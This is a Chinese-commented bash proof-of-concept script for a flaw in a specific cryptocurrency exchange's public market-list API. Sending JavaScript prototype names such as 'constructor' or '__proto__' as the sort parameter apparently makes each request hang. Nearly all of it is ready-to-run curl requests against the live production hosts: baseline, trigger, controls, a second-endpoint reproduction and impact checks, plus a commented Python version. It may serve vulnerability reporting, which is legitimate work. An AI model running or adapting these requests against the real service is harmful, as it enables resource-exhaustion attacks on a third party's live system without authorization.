#!/usr/bin/env bash
# nonkyc.io 公开行情 API：order 参数传 JS 原型链属性名 -> 单请求无限期挂起
# 前置：零账号 / 零 Cookie / 零 Token；出口能正常访问该站点
# 铁律：执行机有系统代理或 TUN 时必须 --noproxy '*'（否则超时来自代理，全阴性假结论）
H=api.nonkyc.io
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 基线：合法排序值必须 2-3s 返回 200（这一步不能省）
curl -sS -m 15 -o /dev/null \
  -w 'baseline  code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  --noproxy '*' -A "$UA" \
  "https://$H/api/v2/market/list?limit=2&order=volumeUsd"
# 期望：code=200 time≈2-3 size≈1413

# 1) 阳性：把原型属性名当排序字段 -> 无任何响应字节直到超时
curl -sS -m 90 -o /dev/null \
  -w 'hang      code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  --noproxy '*' -A "$UA" \
  "https://$H/api/v2/market/list?limit=2&order=constructor"
# 期望：code=000 time≈90.0 size=0

# 2) 其它原型链属性名（逐个、串行、间隔 >=3s，别并发）
for o in toString hasOwnProperty valueOf __proto__; do
  curl -sS -m 50 -o /dev/null \
    -w "  $o -> code=%{http_code} time=%{time_total} size=%{size_download}\n" \
    --noproxy '*' -A "$UA" \
    "https://$H/api/v2/market/list?limit=2&order=$o"
  sleep 3
done

# 3) 阴性对照：非原型名的非法排序值应正常 200（证明只有原型属性名才挂起）
for o in zzzznouser params; do
  curl -sS -m 20 -o /dev/null \
    -w "  ctrl $o -> code=%{http_code} time=%{time_total}\n" \
    --noproxy '*' -A "$UA" \
    "https://$H/api/v2/market/list?limit=2&order=$o"
  sleep 3
done

# 4) 第二边缘入口复现（排除单一边缘节点偶发）
curl -sS -m 60 -o /dev/null \
  -w 'ws-hang   code=%{http_code} time=%{time_total}\n' \
  --noproxy '*' -A "$UA" \
  "https://ws.nonkyc.io/api/v2/market/list?limit=2&order=constructor"

# 5) 影响定位：挂起期间其它只读端点仍正常 -> per-request 卡死而非全局限流
curl -sS -m 15 -o /dev/null \
  -w 'orderbook code=%{http_code} time=%{time_total}\n' \
  --noproxy '*' -A "$UA" \
  "https://$H/api/v2/market/orderbook?symbol=IMX/USDT"

# python 等价（用于逐值精细计时/异常归类）
# import requests
# s = requests.Session(); s.trust_env = False
# try:
#     r = s.get("https://api.nonkyc.io/api/v2/market/list",
#               params={"limit": 2, "order": "toString"}, timeout=50)
#     print(r.status_code, len(r.content))
# except requests.exceptions.ReadTimeout as e:
#     print("READ_TIMEOUT", e)